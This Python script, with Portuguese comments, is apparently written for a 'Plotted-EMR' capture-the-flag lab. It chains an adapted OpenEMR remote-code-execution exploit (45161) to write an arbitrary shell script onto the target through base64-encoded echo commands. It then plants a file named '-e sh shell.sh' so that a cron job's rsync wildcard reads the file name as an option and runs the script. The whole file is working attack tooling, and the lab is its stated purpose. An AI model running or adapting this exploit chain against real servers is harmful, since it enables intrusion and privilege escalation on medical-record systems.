#!/usr/bin/env python3
"""Grava um script curto no diretório explorado pelo cron de Plotted-EMR.

Use somente na Lab Machine da sala, depois de preparar um site próprio no
OpenEMR e adaptar o exploit 45161 para esse site.
"""

import argparse
import base64
import pathlib
import shlex
import subprocess


SCRIPT_ON_TARGET = "/var/www/html/portal/config/shell.sh"
RSYNC_OPTION_ON_TARGET = "/var/www/html/portal/config/-e sh shell.sh"


def run_exploit(args, command):
    result = subprocess.run(
        [
            "python2",
            args.exploit,
            args.url,
            "-u",
            args.user,
            "-p",
            args.password,
            "-c",
            command,
        ],
        capture_output=True,
        text=True,
        check=False,
    )
    if result.returncode != 0 or "Payload executed" not in result.stdout:
        raise SystemExit(
            f"Falha ao executar comando no laboratório (exit={result.returncode}):\n"
            f"{result.stderr or result.stdout}"
        )


def main():
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--url", required=True, help="URL do OpenEMR, incluindo /portal")
    parser.add_argument("--exploit", required=True, help="Cópia adaptada de 45161.py")
    parser.add_argument("--user", required=True, help="Administrador do site temporário")
    parser.add_argument("--password", required=True, help="Senha desse administrador")
    parser.add_argument("script", type=pathlib.Path, help="Script POSIX sh a executar no cron")
    args = parser.parse_args()

    lines = args.script.read_bytes().splitlines(keepends=True)
    if not lines:
        raise SystemExit("O script está vazio")
    for index, line in enumerate(lines):
        encoded = base64.b64encode(line if line.endswith(b"\n") else line + b"\n").decode()
        redirect = ">" if index == 0 else ">>"
        command = (
            f"echo {shlex.quote(encoded)} | base64 -d "
            f"{redirect} {shlex.quote(SCRIPT_ON_TARGET)}"
        )
        run_exploit(args, command)

    run_exploit(args, f"touch -- {shlex.quote(RSYNC_OPTION_ON_TARGET)}")
    print("Script gravado e argumento -e preparado; aguarde o próximo minuto do cron.")


if __name__ == "__main__":
    main()
